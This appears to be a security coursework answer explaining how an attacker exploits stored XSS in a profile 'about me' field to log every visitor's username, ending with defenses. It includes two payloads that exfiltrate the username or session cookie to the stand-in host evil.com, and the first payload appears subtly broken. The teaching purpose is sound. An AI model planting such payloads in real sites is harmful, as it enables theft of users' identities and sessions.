# Question A: Privacy Violation — Cross-Site Scripting (XSS)

## Attack Overview

Eve can discover the usernames of users who visit her profile by abusing the **stored cross-site scripting (XSS)** vulnerability in her "about me" field. Since the platform allows arbitrary HTML content in that field, and that content is rendered and displayed to every visitor who views her profile page, Eve can embed a JavaScript payload that runs in the victim's browser while they are logged in.

## Detailed Attack Steps

### Step 1 — Craft the malicious "about me" payload

Eve inserts the following HTML/JavaScript into her "about me" section:

```html
<img src="https://evil.com/log?user=" onerror="this.src+=';document.cookie'">
```

Or more directly, assuming the username is rendered in a predictable DOM element on the page (e.g., an element with a known ID or class), Eve could use:

```html
<script>
  new Image().src = "https://evil.com/log?user=" + encodeURIComponent(document.getElementById("username").innerText);
</script>
```

### Step 2 — Victim visits Eve's profile

When an authenticated user visits Eve's profile page, the platform renders the victim's profile page. This page includes:
- The logged-in user's username (displayed at the corner of the page).
- Eve's stored "about me" HTML, embedded directly into the page's DOM.

Because the browser treats the entire page as originating from `friendly.com`, the embedded script runs in the context of `friendly.com` — **the same origin as the victim's session**.

### Step 3 — JavaScript exfiltrates the username

The malicious script executes in the victim's browser. It does one of the following:

1. **DOM-based extraction:** If the username is placed in a known HTML element (e.g., `<span id="username">alice</span>`), the script locates that element via `document.getElementById("username")`, reads its text content, and sends it to an attacker-controlled server.

2. **Cookie-based extraction:** If the username is not readily available in the DOM, the script can read `document.cookie` (which contains the session cookie) and send it to the attacker. Eve can then use that session cookie to log in as the victim and directly observe their username on the page.

### Step 4 — Attacker collects the data

The victim's browser makes an HTTP request to `https://evil.com/log?user=alice` (or similar), sending the username as a query parameter. Eve's server logs these requests, and she builds a list of all usernames who have visited her profile.

## Why This Works — Key Observations

1. **Stored XSS:** The malicious HTML is *stored* on the server (in Eve's profile) and served to every visitor. This means the attack does not require the victim to click a specially crafted link — merely visiting Eve's profile triggers it.

2. **Same-origin execution:** Because the script runs on `friendly.com` in the victim's browser, it has full access to the DOM of the profile page, including the logged-in user's username.

3. **No prior knowledge required:** Eve does not need to know in advance who will visit her profile. Every visitor's username is passively recorded.

4. **User visibility:** The problem states that "a user cannot know who visited his profile." The same asymmetry benefits Eve: users visiting her profile are unaware that their presence and identity are being silently harvested via the embedded script.

## Defense Considerations (for completeness)

This attack would be prevented by:
- **Output encoding** (escaping HTML entities) when rendering the "about me" field in the DOM.
- **Content Security Policy (CSP)** headers that disallow inline scripts.
- **HTML sanitization** on the server side to strip or neutralize `<script>` tags and event-handler attributes before storing user-controlled content.
